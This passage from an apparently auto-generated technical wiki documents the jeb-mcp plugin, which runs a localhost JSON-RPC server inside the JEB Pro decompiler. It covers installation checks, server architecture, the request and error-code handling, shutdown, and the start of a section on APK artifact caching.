**Sources**: [jeb-mcp/src/jeb_mcp/MCP.py:817-829](), [jeb-mcp/src/jeb_mcp/MCP.py:263-320]()

### Expected Console Output

After running the script, you should see the following messages in JEB Pro's console/logger window:

```
[MCP] Plugin loaded
[MCP] Plugin running
[MCP] Server started at http://127.0.0.1:16161
```

**Output Explanation**:

| Message | Source | Meaning |
|---------|--------|---------|
| `[MCP] Plugin loaded` | [MCP.py:820]() | `MCP.__init__()` completed successfully |
| `[MCP] Plugin running` | [MCP.py:826]() | `MCP.run()` called, server starting |
| `[MCP] Server started at http://127.0.0.1:16161` | [MCP.py:303-305]() | HTTP server bound to localhost:16161 |

If these messages appear, the plugin is running correctly and ready to accept JSON-RPC requests.

**Sources**: [README.md:18-22](), [README.md:114-117](), [jeb-mcp/src/jeb_mcp/MCP.py:820](), [jeb-mcp/src/jeb_mcp/MCP.py:826](), [jeb-mcp/src/jeb_mcp/MCP.py:303-305]()

## Server Configuration

### Network Binding

The plugin creates an HTTP server with fixed network parameters:

| Parameter | Value | Code Reference |
|-----------|-------|----------------|
| **Host** | `127.0.0.1` (localhost) | [MCP.py:264]() |
| **Port** | `16161` | [MCP.py:265]() |
| **Endpoint** | `/mcp` | [MCP.py:182]() |
| **Protocol** | JSON-RPC 2.0 over HTTP | [MCP.py:163-257]() |

**Connection Details**:
- Full URL: `http://127.0.0.1:16161/mcp`
- Accessible only from local machine (not exposed to network)
- No authentication required (assumes trusted local environment)

**Sources**: [jeb-mcp/src/jeb_mcp/MCP.py:264-265](), [jeb-mcp/src/jeb_mcp/MCP.py:182]()

### Thread Configuration

The HTTP server runs on a daemon thread with the following characteristics:

```mermaid
graph LR
    subgraph Main_Thread["JEB Main Thread"]
        JEB_GUI["JEB GUI<br/>(event loop)"]
    end
    
    subgraph Daemon_Thread["Daemon Thread"]
        SERVER["MCPHTTPServer<br/>serve_forever()"]
        HANDLER["JSONRPCRequestHandler<br/>do_POST()"]
        
        SERVER -->|"handles requests"| HANDLER
    end
    
    JEB_GUI -->|"creates"| Daemon_Thread
    
    Note_Daemon["thread.daemon = True<br/>Exits when JEB closes"]
    Daemon_Thread -.-> Note_Daemon
```

**Thread Properties**:
- **Daemon Mode**: `thread.daemon = True` ([MCP.py:279]())
- **Lifecycle**: Terminates automatically when JEB Pro exits
- **Blocking**: `serve_forever()` runs indefinitely until `shutdown()` called
- **Thread Safety**: All RPC handlers execute on this single thread

**Sources**: [jeb-mcp/src/jeb_mcp/MCP.py:278-281](), [jeb-mcp/src/jeb_mcp/MCP.py:307]()

## Verification and Testing

### Check Server Status

After starting the plugin, verify the server is accessible:

**Method 1: Using check_connection Tool**

From an MCP client (RooCode, Cline, Cursor), call the `check_connection` tool. This performs an HTTP GET request to verify server availability.

**Method 2: Manual HTTP Test**

Use `curl` to test the server:

```bash
curl -X POST http://127.0.0.1:16161/mcp \
  -H "Content-Type: application/json" \
  -d '{"jsonrpc":"2.0","method":"ping","params":[],"id":1}'
```

Expected response:
```json
{"jsonrpc": "2.0", "result": "pong", "id": 1}
```

**Method 3: Check JEB Console**

Monitor JEB Pro's console for any error messages. Silent operation after startup messages indicates successful server initialization.

**Sources**: [jeb-mcp/src/jeb_mcp/MCP.py:327-330]()

### Component Initialization Checklist

```mermaid
graph TB
    START["Start Plugin"] --> INIT["MCP.__init__()"]
    
    INIT --> CHECK1{"Plugin loaded<br/>message?"}
    CHECK1 -->|No| ERROR1["Check JEB console<br/>for exceptions"]
    CHECK1 -->|Yes| RUN["MCP.run(ctx)"]
    
    RUN --> CHECK2{"Plugin running<br/>message?"}
    CHECK2 -->|No| ERROR2["Check CTX is valid<br/>IScript properly loaded"]
    CHECK2 -->|Yes| SERVER["Server.start()"]
    
    SERVER --> CHECK3{"Server started<br/>message?"}
    CHECK3 -->|No| ERROR3["Port conflict<br/>or binding error"]
    CHECK3 -->|Yes| READY["Server Ready"]
    
    READY --> TEST["Test with ping"]
    TEST --> CHECK4{"Returns 'pong'?"}
    CHECK4 -->|No| ERROR4["Check firewall<br/>or port forwarding"]
    CHECK4 -->|Yes| SUCCESS["Setup Complete"]
```

**Sources**: [jeb-mcp/src/jeb_mcp/MCP.py:817-829]()

## Common Issues and Solutions

### Port Already in Use

**Symptom**: Error message `[MCP] Error: Port 13337 is already in use` (note: error message contains wrong port number - bug in code at [MCP.py:312]())

**Cause**: Another process is bound to port 16161, or the plugin was started multiple times.

**Solutions**:

1. **Check for existing MCP instance**:
   ```bash
   # Linux/macOS
   lsof -i :16161
   
   # Windows
   netstat -ano | findstr :16161
   ```

2. **Terminate conflicting process** or restart JEB Pro

3. **Change port number**: Edit `Server.PORT` value at [MCP.py:265]() (requires code modification)

**Sources**: [jeb-mcp/src/jeb_mcp/MCP.py:308-315]()

### Script Not Appearing in Selector

**Symptom**: `MCP.py` does not appear in File → Scripts → Scripts selector...

**Possible Causes and Solutions**:

| Cause | Solution |
|-------|----------|
| File not in scripts directory | Verify file path: `$JEB_INSTALLATION_DIR/scripts/MCP.py` |
| File permissions | Ensure JEB process can read the file: `chmod 644 MCP.py` |
| Syntax error in script | Check for Python 2.7 compatibility issues |
| Scripts directory not configured | Check JEB preferences for scripts directory path |

**Sources**: [README.md:16-18]()

### No Console Output

**Symptom**: Script appears to run but no `[MCP]` messages appear in console.

**Possible Causes**:

1. **JEB Console Not Visible**: Open **View → Console** or **View → Log** in JEB Pro
2. **Output Redirected**: Check JEB log files in user home directory
3. **Script Execution Failed Silently**: Check JEB error logs for exceptions

**Sources**: [jeb-mcp/src/jeb_mcp/MCP.py:820](), [jeb-mcp/src/jeb_mcp/MCP.py:826]()

### Server Starts But Cannot Connect

**Symptom**: Console shows "Server started" but FastMCP server cannot connect.

**Debugging Steps**:

1. **Verify localhost resolution**:
   ```bash
   ping 127.0.0.1
   ```

2. **Check firewall rules**: Ensure localhost traffic on port 16161 is allowed

3. **Test direct connection**:
   ```bash
   curl http://127.0.0.1:16161/mcp
   ```

4. **Check for proxy settings**: Ensure no proxy intercepts localhost connections

**Sources**: [jeb-mcp/src/jeb_mcp/MCP.py:264-265]()

## Plugin Lifecycle Management

### Stopping the Plugin

The plugin stops automatically when JEB Pro exits. The `MCP.term()` method handles cleanup:

**Shutdown Sequence**:

```mermaid
sequenceDiagram
    participant JEB_GUI as "JEB Pro GUI"
    participant MCP_class as "MCP(IScript)"
    participant Server_class as "Server"
    participant Thread as "daemon Thread"
    participant HTTPServer as "MCPHTTPServer"
    
    JEB_GUI->>JEB_GUI: User closes JEB
    JEB_GUI->>MCP_class: term()
    activate MCP_class
    
    MCP_class->>Server_class: stop()
    activate Server_class
    
    Server_class->>Server_class: running = False
    Server_class->>HTTPServer: shutdown()
    activate HTTPServer
    HTTPServer-->>Server_class: 
    deactivate HTTPServer
    
    Server_class->>HTTPServer: server_close()
    activate HTTPServer
    HTTPServer-->>Server_class: 
    deactivate HTTPServer
    
    Server_class->>Thread: join()
    activate Thread
    Thread-->>Server_class: 
    deactivate Thread
    
    Server_class->>JEB_GUI: print("[MCP] Server stopped")
    Server_class-->>MCP_class: return
    deactivate Server_class
    deactivate MCP_class
```

**Cleanup Actions**:
1. Set `running = False` flag ([MCP.py:287]())
2. Call `server.shutdown()` to stop accepting requests ([MCP.py:289]())
3. Call `server.server_close()` to release port binding ([MCP.py:290]())
4. Wait for thread termination with `thread.join()` ([MCP.py:292]())

**Sources**: [jeb-mcp/src/jeb_mcp/MCP.py:828-829](), [jeb-mcp/src/jeb_mcp/MCP.py:283-294]()

### Restarting the Plugin

To restart the plugin after stopping it:

1. **Option 1: Restart JEB Pro** (cleanest method)
2. **Option 2: Re-run script** from Scripts selector (if `term()` was called cleanly)

**Note**: Running the script multiple times without proper cleanup may result in port conflicts.

**Sources**: [jeb-mcp/src/jeb_mcp/MCP.py:272-276]()

## Next Steps

After successfully installing and starting the plugin:

1. **Set up the FastMCP Server**: See [Running the Server](#3.3) for instructions on launching the MCP protocol translation layer
2. **Configure MCP Clients**: See [Client Configuration](#5) for RooCode, Cline, and Cursor setup
3. **Verify End-to-End Connectivity**: Use the `check_connection` tool documented in [Connectivity and Health](#4.1)
4. **Learn the API**: Review the [API Reference](#4) to understand available operations

For details on the JSON-RPC server implementation, see [JSON-RPC Server](#2.2).

**Sources**: [README.md:23-24](), [README.md:32-127]()

---

# Page: JSON-RPC Server

# JSON-RPC Server

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [jeb-mcp/src/jeb_mcp/MCP.py](jeb-mcp/src/jeb_mcp/MCP.py)

</details>



This document describes the JSON-RPC server implementation that runs inside JEB Pro as part of the MCP.py plugin. This server listens on `localhost:16161` and exposes JEB Pro's decompilation and analysis capabilities through a JSON-RPC 2.0 interface.

**Scope**: This page covers the HTTP server architecture, protocol implementation, method registration, request handling, and error codes. For information about starting and stopping the server, see [Installation and Setup](#2.1) and [Plugin Lifecycle](#2.4). For details about how the FastMCP server connects to this JSON-RPC server, see [JSON-RPC Client](#3.2).

---

## Server Architecture

The JSON-RPC server is implemented using a layered architecture with four primary components working together to handle requests:

**Server Architecture Components**

```mermaid
graph TB
    subgraph "Server Class (lines 263-320)"
        Server["Server"]
        ServerThread["server_thread<br/>(daemon thread)"]
        ServerInstance["server<br/>(MCPHTTPServer instance)"]
    end
    
    subgraph "HTTP Layer"
        MCPHTTPServer["MCPHTTPServer<br/>(BaseHTTPServer.HTTPServer)"]
        RequestHandler["JSONRPCRequestHandler<br/>(BaseHTTPRequestHandler)"]
    end
    
    subgraph "RPC Dispatch Layer"
        RPCRegistry["RPCRegistry<br/>(method registry)"]
        Methods["methods dict<br/>{method_name: function}"]
    end
    
    subgraph "Business Logic"
        JSONRPCMethods["@jsonrpc decorated functions<br/>(ping, get_manifest, etc.)"]
    end
    
    Server --> ServerThread
    ServerThread --> ServerInstance
    ServerInstance --> MCPHTTPServer
    MCPHTTPServer --> RequestHandler
    RequestHandler --> RPCRegistry
    RPCRegistry --> Methods
    Methods --> JSONRPCMethods
    
    Network["TCP Socket<br/>127.0.0.1:16161"] --> MCPHTTPServer
```

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:263-320](), [jeb-mcp/src/jeb_mcp/MCP.py:163-257](), [jeb-mcp/src/jeb_mcp/MCP.py:91-152]()

### Server Class

The `Server` class manages the HTTP server lifecycle. It creates and controls an HTTP server instance running on a daemon thread.

| Property | Value | Description |
|----------|-------|-------------|
| `HOST` | `"127.0.0.1"` | Server binds to localhost only |
| `PORT` | `16161` | Fixed port for JSON-RPC endpoint |
| `server` | `MCPHTTPServer` | HTTP server instance (set in thread) |
| `server_thread` | `threading.Thread` | Daemon thread running `serve_forever()` |
| `running` | `bool` | Server state flag |

**Key Methods**:
- `start()` [jeb-mcp/src/jeb_mcp/MCP.py:272-281](): Creates daemon thread and starts server
- `stop()` [jeb-mcp/src/jeb_mcp/MCP.py:283-294](): Shuts down server and joins thread
- `_run_server()` [jeb-mcp/src/jeb_mcp/MCP.py:296-319](): Thread target that creates and runs the HTTP server

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:263-320]()

### MCPHTTPServer

A minimal subclass of `BaseHTTPServer.HTTPServer` with socket reuse disabled.

```python
class MCPHTTPServer(BaseHTTPServer.HTTPServer):
    allow_reuse_address = False
```

Setting `allow_reuse_address = False` prevents port conflicts when the server is restarted quickly. This ensures that if the port is already in use, the server will fail immediately with an error rather than silently binding to a stale socket.

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:259-261]()

### JSONRPCRequestHandler

The request handler processes incoming HTTP POST requests to the `/mcp` endpoint. It validates JSON-RPC requests, dispatches to the appropriate method, and formats responses.

**Request Handler Flow**

```mermaid
sequenceDiagram
    participant Client as FastMCP Client
    participant Handler as JSONRPCRequestHandler
    participant Registry as RPCRegistry
    participant Method as @jsonrpc Function
    
    Client->>Handler: POST /mcp<br/>Content-Type: application/json
    
    Handler->>Handler: Check path == "/mcp"
    alt Invalid endpoint
        Handler-->>Client: Error -32098<br/>"Invalid endpoint"
    end
    
    Handler->>Handler: Read Content-Length bytes
    Handler->>Handler: json.loads(request_body)
    alt JSON parse error
        Handler-->>Client: Error -32700<br/>"Parse error"
    end
    
    Handler->>Handler: Validate JSON-RPC 2.0 format
    alt Invalid format
        Handler-->>Client: Error -32600<br/>"Invalid Request"
    end
    
    Handler->>Registry: dispatch(method, params)
    Registry->>Registry: Lookup method in registry
    alt Method not found
        Registry-->>Handler: JSONRPCError -32601
        Handler-->>Client: Error -32601<br/>"Method not found"
    end
    
    Registry->>Registry: Validate parameters
    alt Invalid params
        Registry-->>Handler: JSONRPCError -32602
        Handler-->>Client: Error -32602<br/>"Invalid params"
    end
    
    Registry->>Method: func(*args) or func(**kwargs)
    Method-->>Registry: Return result
    Registry-->>Handler: result
    
    Handler->>Handler: Build JSON response
    Handler-->>Client: 200 OK<br/>{"jsonrpc":"2.0","id":X,"result":...}
```

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:163-257]()

**Key Methods**:
- `do_POST()` [jeb-mcp/src/jeb_mcp/MCP.py:178-252](): Handles all POST requests
- `send_jsonrpc_error()` [jeb-mcp/src/jeb_mcp/MCP.py:164-176](): Sends error responses
- `log_message()` [jeb-mcp/src/jeb_mcp/MCP.py:254-256](): Suppresses HTTP logging

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:163-257]()

### RPCRegistry

The `RPCRegistry` class maintains a dictionary mapping method names to callable functions. It handles method registration via the `@jsonrpc` decorator and provides the dispatch mechanism with parameter validation.

**Registry Structure**

```mermaid
graph LR
    subgraph "RPCRegistry Instance"
        MethodsDict["methods: dict"]
        RegisterFunc["register(func)"]
        DispatchFunc["dispatch(method, params)"]
    end
    
    subgraph "Registered Methods"
        Ping["'ping' -> ping()"]
        GetManifest["'get_manifest' -> get_manifest()"]
        GetMethod["'get_method_decompiled_code' -> get_method_decompiled_code()"]
        Others["... 13 more methods"]
    end
    
    RegisterFunc --> MethodsDict
    MethodsDict --> Ping
    MethodsDict --> GetManifest
    MethodsDict --> GetMethod
    MethodsDict --> Others
    DispatchFunc --> MethodsDict
```

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:91-152]()

**Dispatch Logic**:

The `dispatch()` method [jeb-mcp/src/jeb_mcp/MCP.py:99-151]() performs these steps:

1. **Method Lookup**: Check if `method` exists in `self.methods` dict
2. **Type Hints Extraction**: Call `get_type_hints(func)` to get parameter types
3. **Parameter Format Check**: Validate that `params` is either a list or dict
4. **Parameter Count/Name Validation**: Ensure parameters match function signature
5. **Function Invocation**: Call `func(*args)` or `func(**kwargs)`
6. **Return Result**: Return the function's result to the caller

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:91-152]()

---

## Protocol Implementation

The server implements JSON-RPC 2.0 over HTTP POST requests. All communication uses JSON encoding with UTF-8 charset.

### Endpoint

The server exposes a single endpoint:

| Property | Value |
|----------|-------|
| URL | `http://127.0.0.1:16161/mcp` |
| Method | `POST` only |
| Content-Type | `application/json` |

Requests to any path other than `/mcp` result in error code `-32098` ("Invalid endpoint").

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:181-184]()

### Request Format

All requests must conform to JSON-RPC 2.0 specification:

```json
{
  "jsonrpc": "2.0",
  "method": "method_name",
  "params": [...] or {...},
  "id": 1
}
```

**Required Fields**:

| Field | Type | Description |
|-------|------|-------------|
| `jsonrpc` | string | Must be exactly `"2.0"` |
| `method` | string | Name of the method to call |
| `id` | any | Request identifier (returned in response) |

**Optional Fields**:

| Field | Type | Description |
|-------|------|-------------|
| `params` | array or object | Method parameters (defaults to `[]` if omitted) |

**Parameter Formats**:

The server supports two parameter passing styles:

1. **Positional (array)**: `"params": ["value1", "value2"]`
   - Parameters are matched to function arguments by position
   - Array length must exactly match function parameter count

2. **Named (object)**: `"params": {"arg1": "value1", "arg2": "value2"}`
   - Parameters are matched by name
   - Object keys must exactly match function parameter names

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:194-219]()

### Response Format

**Success Response**:

```json
{
  "jsonrpc": "2.0",
  "id": 1,
  "result": <any>
}
```

The `result` field contains the return value from the invoked method. It can be any JSON-serializable value (string, number, boolean, null, array, or object).

**Error Response**:

```json
{
  "jsonrpc": "2.0",
  "id": 1,
  "error": {
    "code": -32600,
    "message": "Invalid Request",
    "data": "additional error info (optional)"
  }
}
```

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:202-246]()

---

## Method Registration

Methods are exposed to JSON-RPC clients through the `@jsonrpc` decorator. This decorator registers the function with the global `rpc_registry` instance.

**Method Registration Flow**

```mermaid
graph TB
    FunctionDef["Function Definition<br/>def ping():<br/>    return 'pong'"]
    Decorator["@jsonrpc decorator<br/>(line 157-161)"]
    Registry["Global rpc_registry<br/>(RPCRegistry instance)"]
    MethodsDict["methods dict<br/>{'ping': ping}"]
    
    FunctionDef --> Decorator
    Decorator --> Registry
    Registry --> MethodsDict
    
    RequestHandler["JSONRPCRequestHandler"] --> Registry
    Registry -.->|dispatch()| MethodsDict
```

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:154-161](), [jeb-mcp/src/jeb_mcp/MCP.py:327-330]()

### Decorator Usage

```python
@jsonrpc
def method_name(param1, param2):
    """Method description"""
    # Implementation
    return result
```

The decorator performs a single action: it calls `rpc_registry.register(func)` and returns the function unchanged. This allows the function to be both called directly in Python code and invoked remotely via JSON-RPC.

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:157-161]()

### Registered Methods

The MCP.py plugin registers 16 methods through the `@jsonrpc` decorator:

| Category | Methods |
|----------|---------|
| Connectivity | `ping` |
| Manifest | `get_manifest` |
| Activities | `get_all_exported_activities`, `get_exported_activities_count`, `get_an_exported_activity_by_index` |
| Decompilation | `get_class_decompiled_code`, `get_method_decompiled_code` |
| Analysis | `get_method_callers`, `get_method_overrides` |
| Introspection | `get_superclass`, `get_interfaces`, `get_class_methods`, `get_class_fields` |
| Refactoring | `rename_class_name`, `rename_method_name`, `rename_class_field` |

For detailed information about each method's parameters and return values, see [API Reference](#4).

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:327-811]()

---

## Request Processing

The complete request processing pipeline involves validation, dispatch, execution, and response formatting.

**Complete Request Processing Pipeline**

```mermaid
graph TB
    Start["HTTP POST /mcp"] --> ReadBody["Read Content-Length bytes"]
    ReadBody --> ParseJSON["json.loads(request_body)"]
    
    ParseJSON --> ValidateFormat["Validate JSON-RPC 2.0 format"]
    ValidateFormat --> CheckFields["Check required fields:<br/>jsonrpc, method, id"]
    
    CheckFields --> LookupMethod["RPCRegistry.dispatch()<br/>Look up method in registry"]
    LookupMethod --> MethodFound{"Method<br/>exists?"}
    
    MethodFound -->|No| Error32601["JSONRPCError -32601<br/>Method not found"]
    MethodFound -->|Yes| GetTypeHints["get_type_hints(func)"]
    
    GetTypeHints --> ValidateParams["Validate params against<br/>function signature"]
    ValidateParams --> ParamsValid{"Params<br/>valid?"}
    
    ParamsValid -->|No| Error32602["JSONRPCError -32602<br/>Invalid params"]
    ParamsValid -->|Yes| InvokeFunction["Invoke func(*args) or func(**kwargs)"]
    
    InvokeFunction --> ExecutionSuccess{"Success?"}
    ExecutionSuccess -->|Exception| Error32603["JSONRPCError -32603<br/>Internal error + traceback"]
    ExecutionSuccess -->|Yes| BuildResponse["Build success response<br/>{result: ...}"]
    
    Error32601 --> SerializeError["Build error response"]
    Error32602 --> SerializeError
    Error32603 --> SerializeError
    
    BuildResponse --> SendResponse["Send HTTP 200 OK<br/>Content-Type: application/json"]
    SerializeError --> SendResponse
    
    SendResponse --> End["Close connection"]
```

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:178-252](), [jeb-mcp/src/jeb_mcp/MCP.py:99-151]()

### Parameter Validation

The `RPCRegistry.dispatch()` method validates parameters differently based on format:

**Array Parameters** [jeb-mcp/src/jeb_mcp/MCP.py:110-131]():
1. Count parameters: `len(params) == len(hints)`
2. Map parameters by position to function arguments
3. Invoke: `func(*converted_params)`

**Object Parameters** [jeb-mcp/src/jeb_mcp/MCP.py:132-147]():
1. Check parameter names: `set(params.keys()) == set(hints.keys())`
2. Map parameters by name to function arguments
3. Invoke: `func(**converted_params)`

**Note**: The Python 2.7/Jython implementation skips detailed type validation that would be present in a modern Python 3 implementation. This is due to limited `typing` module support in Python 2.7.

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:99-151]()

---

## Error Handling

The server uses the `JSONRPCError` exception class to signal protocol-level errors. This exception is caught by the request handler and formatted into a JSON-RPC error response.

### JSONRPCError Class

```python
class JSONRPCError(Exception):
    def __init__(self, code, message, data=None):
        Exception.__init__(self, message)
        self.code = code
        self.message = message
        self.data = data
```

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:83-89]()

### Error Codes

The server implements standard JSON-RPC 2.0 error codes plus one custom code:

| Code | Name | Description | Raised By |
|------|------|-------------|-----------|
| `-32700` | Parse error | Invalid JSON in request body | JSONRPCRequestHandler [line 199]() |
| `-32600` | Invalid Request | Missing required fields or invalid JSON-RPC version | JSONRPCRequestHandler [line 210, 212, 214]() |
| `-32601` | Method not found | Method name not in registry | RPCRegistry.dispatch() [line 101]() |
| `-32602` | Invalid params | Wrong number of params or param names | RPCRegistry.dispatch() [line 112, 135]() |
| `-32603` | Internal error | Unhandled exception during method execution | JSONRPCRequestHandler [line 226-232]() |
| `-32098` | Invalid endpoint | Request path is not `/mcp` | JSONRPCRequestHandler [line 183]() |

**Custom Error Code**: `-32098` is a non-standard code used to reject requests to incorrect endpoints. This provides better error messages than using `-32600` for routing issues.

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:83-89](), [jeb-mcp/src/jeb_mcp/MCP.py:163-252](), [jeb-mcp/src/jeb_mcp/MCP.py:99-151]()

### Error Response Examples

**Method Not Found**:
```json
{
  "jsonrpc": "2.0",
  "id": 1,
  "error": {
    "code": -32601,
    "message": "Method 'nonexistent_method' not found"
  }
}
```

**Invalid Params**:
```json
{
  "jsonrpc": "2.0",
  "id": 2,
  "error": {
    "code": -32602,
    "message": "Invalid params: expected 2 arguments, got 1"
  }
}
```

**Internal Error**:
```json
{
  "jsonrpc": "2.0",
  "id": 3,
  "error": {
    "code": -32603,
    "message": "Internal error (please report a bug)",
    "data": "Traceback (most recent call last):\n  File ..."
  }
}
```

Note that internal errors include the full Python traceback in the `data` field, which is valuable for debugging.

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:222-232]()

---

## Server Lifecycle

The server lifecycle is managed by the `Server` class and controlled by the MCP plugin's `run()` and `term()` methods.

**Server Lifecycle State Diagram**

```mermaid
stateDiagram-v2
    [*] --> Stopped: Initial state
    
    Stopped --> Starting: Server.start() called
    
    Starting --> ThreadCreation: Create daemon thread
    ThreadCreation --> Binding: Thread executes _run_server()
    Binding --> ServerRunning: HTTPServer binds to 127.0.0.1:16161
    
    Binding --> BindError: Port already in use
    BindError --> Stopped: Set running=False
    
    state ServerRunning {
        [*] --> Idle
        Idle --> Processing: POST request arrives
        Processing --> Dispatching: Parse JSON-RPC
        Dispatching --> Executing: RPCRegistry.dispatch()
        Executing --> Responding: Format response
        Responding --> Idle
    }
    
    ServerRunning --> Stopping: Server.stop() called
    
    Stopping --> Shutdown: server.shutdown()
    Shutdown --> ServerClose: server.server_close()
    ServerClose --> ThreadJoin: thread.join()
    ThreadJoin --> Stopped
    
    Stopped --> [*]
```

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:263-320]()

### Starting the Server

The `start()` method [jeb-mcp/src/jeb_mcp/MCP.py:272-281]() creates a daemon thread that runs the HTTP server:

1. Check if already running (prevent duplicate starts)
2. Create a `threading.Thread` with target `_run_server`
3. Set `daemon = True` (allows JEB to exit without waiting for thread)
4. Set `running = True`
5. Start the thread

The actual server creation happens in the thread's `_run_server()` method [jeb-mcp/src/jeb_mcp/MCP.py:296-319]() to properly handle binding errors on the worker thread.

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:272-281](), [jeb-mcp/src/jeb_mcp/MCP.py:296-319]()

### Running the Server

When the server is running, the `serve_forever()` method [jeb-mcp/src/jeb_mcp/MCP.py:307]() blocks the daemon thread and processes incoming requests. Each request is handled synchronously by the same thread.

**Threading Model**: The server uses a **single-threaded request handler**. Only one JSON-RPC request can be processed at a time. This is acceptable because:
- Most operations are fast (< 1 second)
- APK decompilation is CPU-bound, so parallelism wouldn't help
- The server is designed for development/analysis workflows, not production load

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:296-319]()

### Stopping the Server

The `stop()` method [jeb-mcp/src/jeb_mcp/MCP.py:283-294]() performs graceful shutdown:

1. Check if server is running
2. Set `running = False`
3. Call `server.shutdown()` (stops `serve_forever()` loop)
4. Call `server.server_close()` (closes socket)
5. Call `thread.join()` (waits for thread to exit)
6. Print "[MCP] Server stopped"

This is called automatically when the MCP plugin's `term()` method is invoked during JEB shutdown.

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:283-294](), [jeb-mcp/src/jeb_mcp/MCP.py:828-829]()

### Port Conflict Handling

If port 16161 is already in use, the server prints an error and sets `running = False`:

```python
except OSError as e:
    if e.errno == 98 or e.errno == 10048:  # Linux/Windows error codes
        print("[MCP] Error: Port 13337 is already in use")
    else:
        print("[MCP] Server error: {0}".format(e))
    self.running = False
```

**Note**: There is a bug in line 312 where the error message says "Port 13337" instead of "Port 16161". This is a harmless typo that does not affect functionality.

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:308-315]()

---

## Connection from FastMCP

The FastMCP server (server.py) connects to this JSON-RPC server using the `make_jsonrpc_request()` function. For details about the client-side implementation, see [JSON-RPC Client](#3.2).

**Client-Server Interaction**

```mermaid
sequenceDiagram
    participant FastMCP as FastMCP Server<br/>(server.py)
    participant HTTP as HTTP Connection<br/>127.0.0.1:16161
    participant Handler as JSONRPCRequestHandler
    participant Registry as RPCRegistry
    participant Method as @jsonrpc Function
    
    FastMCP->>HTTP: POST /mcp<br/>{"jsonrpc":"2.0","method":"ping","id":1}
    HTTP->>Handler: Forward request
    Handler->>Handler: Validate JSON-RPC format
    Handler->>Registry: dispatch("ping", [])
    Registry->>Method: ping()
    Method-->>Registry: "pong"
    Registry-->>Handler: "pong"
    Handler-->>HTTP: {"jsonrpc":"2.0","id":1,"result":"pong"}
    HTTP-->>FastMCP: Return response
```

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:163-257]()

---

## Configuration

The server has minimal configuration, all hardcoded in the `Server` class:

| Setting | Value | Location |
|---------|-------|----------|
| Host | `127.0.0.1` | [line 264]() |
| Port | `16161` | [line 265]() |
| Endpoint | `/mcp` | [line 182]() |
| Socket reuse | Disabled | [line 260]() |
| Thread mode | Daemon | [line 279]() |
| Request handler | Synchronous (single-threaded) | [line 307]() |

These values are not configurable without modifying the source code. The localhost-only binding ensures the server cannot be accessed remotely, which is appropriate for a development tool.

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:259-320]()

---

# Page: APK Artifact Management

# APK Artifact Management

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [jeb-mcp/src/jeb_mcp/MCP.py](jeb-mcp/src/jeb_mcp/MCP.py)

</details>



This document describes the APK artifact management system in the JEB MCP plugin. This system handles the loading, caching, and lifecycle management of Android APK files that are processed by JEB Pro's analysis engine.

The artifact management system prevents memory exhaustion by implementing a FIFO queue with a maximum capacity of 10 simultaneously loaded APK files. When this limit is reached, the oldest artifact is automatically unloaded before a new one is loaded.

For information about how the JSON-RPC server dispatches requests that trigger artifact loading, see [JSON-RPC Server](#2.2). For details on the overall plugin lifecycle, see [Plugin Lifecycle](#2.4).

## Purpose and Scope

The artifact management system solves a critical resource constraint: JEB Pro's in-memory representation of decompiled APK files can consume significant memory. Without management, analyzing multiple APK files in a single session would eventually exhaust available memory and crash the JEB process.

The system provides:
- **Lazy loading**: APK files are only loaded when first accessed
- **Automatic unloading**: Oldest artifacts are destroyed when the cache limit is reached
- **Reuse detection**: Already-loaded APK files are returned from the cache without reprocessing
- **Per-APK data caching**: Expensive computations (like manifest parsing and exported activity enumeration) are cached

---

## Core Data Structures

### Artifact Queue

The artifact queue is a simple FIFO list that tracks loaded artifacts in chronological order. The global `artifactQueue` variable maintains this list.

```mermaid
graph LR
    subgraph "artifactQueue (FIFO List)"
        A1["LiveArtifact 1<br/>(oldest)"]
        A2["LiveArtifact 2"]
        A3["LiveArtifact 3"]
        A4["..."]
        A10["LiveArtifact 10<br/>(newest)"]
    end
    
    A1 --> A2
    A2 --> A3
    A3 --> A4
    A4 --> A10
    
    subgraph "Operations"
        ADD["addArtifactToQueue()<br/>append to end"]
        GET["getArtifactFromQueue()<br/>pop from front"]
        CLEAR["clearArtifactQueue()<br/>reset to empty"]
    end
    
    ADD -->|"when MAX_OPENED_ARTIFACTS<br/>not exceeded"| A10
    GET -->|"returns and removes"| A1
    CLEAR -->|"empties"| A1
```

**Diagram: Artifact Queue Structure and Operations**

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:334-353]()

### Queue Management Functions

| Function | Purpose | Returns |
|----------|---------|---------|
| `addArtifactToQueue(artifact)` | Appends a LiveArtifact to the end of the queue | None |
| `getArtifactFromQueue()` | Removes and returns the oldest artifact from the front | LiveArtifact or None |
| `clearArtifactQueue()` | Resets the queue to an empty list | None |

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:334-353]()

### Cache Configuration

The system uses a single constant to control cache size:

```python
MAX_OPENED_ARTIFACTS = 10
```

This limit was chosen to balance between:
- **Performance**: Keeping recently-used APKs in memory for fast access
- **Memory constraints**: Preventing excessive memory consumption in long-running JEB sessions

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:355]()

---

## Per-APK Data Cache

In addition to caching the artifacts themselves, the system maintains a global dictionary `apk_cached_data` that stores computed results for the currently loaded APK files.

### Cached Data Types

